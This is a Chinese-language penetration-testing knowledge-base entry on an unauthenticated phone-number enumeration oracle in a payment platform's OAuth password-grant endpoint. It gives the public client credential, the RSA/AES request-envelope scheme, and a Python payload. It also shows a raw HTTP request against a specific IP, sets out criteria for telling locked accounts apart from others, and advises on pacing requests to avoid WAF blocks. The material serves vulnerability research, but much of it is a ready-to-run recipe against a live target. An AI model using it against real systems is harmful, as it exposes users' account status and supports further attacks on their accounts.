# KDpay / FEBS-Cloud 信封网关 `/<10位NS>/oauth/token` password grant：未认证「已注册且被锁定」手机号 oracle

> 同一端点、不同结论面：kb#39730 讲的是客户端认证过滤层上 `febs:123456` 验活（weak-credential，上限 0）；
> 本条讲的是**已穿过过滤层后的 password grant 差异化报错**（info-expose，可做账号枚举）。
> 信封自包含客户端见 kb#39654；同网关匿名发码见 kb#39687；PEM 取法见 kb#39508。

## 1. 结论（一句话）

`/<NS>/oauth/token` 的 `grant_type=password` 在**零用户凭据**（只有公开客户端 `app:123456` 的 Basic）下即可对任意手机号做口令校验，
且对「已注册且被锁定」的账号返回专属文案：

| 账号状态 | 解密后 message | HTTP | 长度 | md5（本轮实例） |
|---|---|---|---|---|
| 已注册 + 已锁定 | `用户已被锁定，请联系管理员` | 500 | 108B | `aedd545455461b562dedf464d8ca754c` |
| 不存在 / 未锁定（口令错） | `用户名或密码错误` | 500 | 88B | `7da9a15ae4fb0fe152ba658f88224064` |

→ 未认证的「手机号已注册且被锁定」存在性 oracle，可用于手机号账号枚举 + 锁定态摸底。
定级 **low**（本身不给出可用凭据，只泄露账号状态）。

**明确边界（别写过头）**：该文案只对**锁定态**账号是有效信号。
对正常账号（未锁定）即使手机号真实存在，用的也是 `用户名或密码错误` 这一支 ——
所以本 oracle **不能**区分「未锁定的真实账号」与「不存在账号」。

## 2. 前置条件

| 项 | 要求 |
|---|---|
| 目标 | 网关可达；本例裸 IP `http://<GW_HOST>` 80 端口，同族镜像行为一致 |
| 命名空间 | 外层路径首段 10 位随机串（本例 `/AnMjSjfe87`），从 APK outer path / 前端 bundle / 客服 iframe 取，**不要猜** |
| 信封能力 | `encrypt_version: 1.0`、`encrypt_router: <NS>`、`encrypt_p: base64(RSA-1024 PKCS1v1.5 117B 分块(...))`、body `base64(AES-128-CBC/PKCS7(内层JSON))` |
| 密钥材料 | 官方 APK `assets/flutter_assets/assets/encrypt/api_public.pem`（造信封）+ `api_private.pem`（解响应）；公开分发文件，非凭据 |
| 客户端凭据 | `app:123456`（`Authorization: Basic YXBwOjEyMzQ1Ng==`），来自公开 SPA bundle 的 OAuth client，不是任何用户口令 |
| 身份 | 零 Cookie、零用户 token、零验证码 |
| 网络 | 有 TUN/系统代理必须 `curl --noproxy '*'` / `requests trust_env=False`，否则代理挑战页会造假 200 |
| 速率 | 单发间隔 ≥20–25s；429 冷却 ≥45s |

## 3. 复现

```bash
# 0) 基线：确认网关可达、未被限流/封禁
curl -s --noproxy '*' -A 'Mozilla/5.0' \
  "http://<GW_HOST>/<NS>/policy/getVersion"
#   期望 200 / 376B {"code":200,"data":{"versionNumber":"1.0.103",...}}
```

```python
# 1) 用信封客户端（见 kb#39654 的 enc/dec/call，换 NS 与 path 即可）发 password grant
#    内层明文：
payload = {
  "method": "POST",
  "path": "/<NS>/oauth/token",
  "params": {
    "grant_type": "password",
    "username": "<手机号>",
    "password": hashlib.sha256(b"<猜测口令>").hexdigest()[:20]   # 20 位截断 sha256
  },
  "uid": ""
}
#    外层头：
#      Content-Type: application/json
#      Authorization: Basic YXBwOjEyMzQ1Ng==      # app:123456，公开客户端
#      encrypt_version: 1.0
#      encrypt_router: <NS>
#      encrypt_p: <RSA(...)>
```

响应体是 `encrypt_res_p`，用 `api_private.pem` 分块解密后看 `message`。

```text
# 2) 对照（实测原始形态，已脱敏）
POST /AnMjSjfe87/oauth/token HTTP/1.1
Host: 191.223.209.47
Authorization: Basic YXBwOjEyMzQ1Ng==
encrypt_version: 1.0
encrypt_router: AnMjSjfe87
encrypt_p: <RSA(...)>
Content-Type: application/json

<base64(AES-128-CBC({"method":"POST","path":"/AnMjSjfe87/oauth/token",
  "params":{"grant_type":"password","username":"188****8888",
            "password":"<sha256前20位>"}, ...}))>

--- 已注册且锁定号：HTTP/1.1 500，108B（解密）
{"code":500,"message":"用户已被锁定，请联系管理员"}

--- 虚构号 13000000009 / 其余格式号：HTTP/1.1 500，88B（解密）
{"code":500,"message":"用户名或密码错误"}
```

## 4. 判据（缺一不成立）

1. 步骤 0 返回 200 且含 `versionNumber` —— 证网关未被封/未限流，避免把 WAF 页当业务响应；
2. 以**确定不存在**的手机号发一次，得到 `用户名或密码错误` / 88B，作为基线；
3. 待测号返回 `用户已被锁定，请联系管理员` / 108B，且与基线的**文案、字节数、md5 都不同**；
4. 同号再发一次结果稳定（排除单发随机文案/WAF 干扰）。

→ 说明该文案是**账号级状态**而非泛化报错，即可判定该手机号为「已注册且被锁定」。

## 5. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| `500/43B {"message":"未找到该资源"}` | 命名空间错，或该实例不同族（见 kb#39624 判别法） |
| `426 Please upgrade to encrypted requests` | 信封头缺失；或误用 H5 的 `encrypt-key` + AES-256-ECB（本网关不认） |
| `401/0B` + `WWW-Authenticate: Basic realm="oauth2/client"` | 客户端 Basic 被过滤层拒（换回 `app:123456`；不要把 `febs:123456` 当成必然在册） |
| `请使用手机号登陆` | username 传了非手机号（如 `febs`），说明只收手机号账户 |
| 解密乱码 | 漏 `urldecode`（服务端把 `+` 当空格）；或漏 AES 解/漏 RSA 分块（1024bit → 117B，不是 128B） |
| 全部号都回「用户已被锁定」 | 说明该实例把口令错误也归到锁定文案 → oracle 不成立，停手 |
| 全部号都回「用户名或密码错误」 | 目标没有锁定账号，或该分支文案被统一化 → 本条在此目标无产出 |
| `429 访问频率超限` | 本族 WAF 会升级硬封 —— 立即停手冷却，别用变体刷 |

## 6. 关联条目

- kb#39730 —— 同端点：`febs:123456` 在客户端认证过滤层验活（weak-credential，上限 0）
- kb#39654 —— 同族网关自包含信封客户端（enc/dec/call 可直接复用）
- kb#39687 —— 同网关 `/<NS>/register/send/emailCode/{email}` 匿名发码
- kb#39624 —— 白标客服后端域名族判别法

## 7. 取证

`/opt/artex/data/tasks/41/i_democred/democred_results.jsonl`；2026-11-19。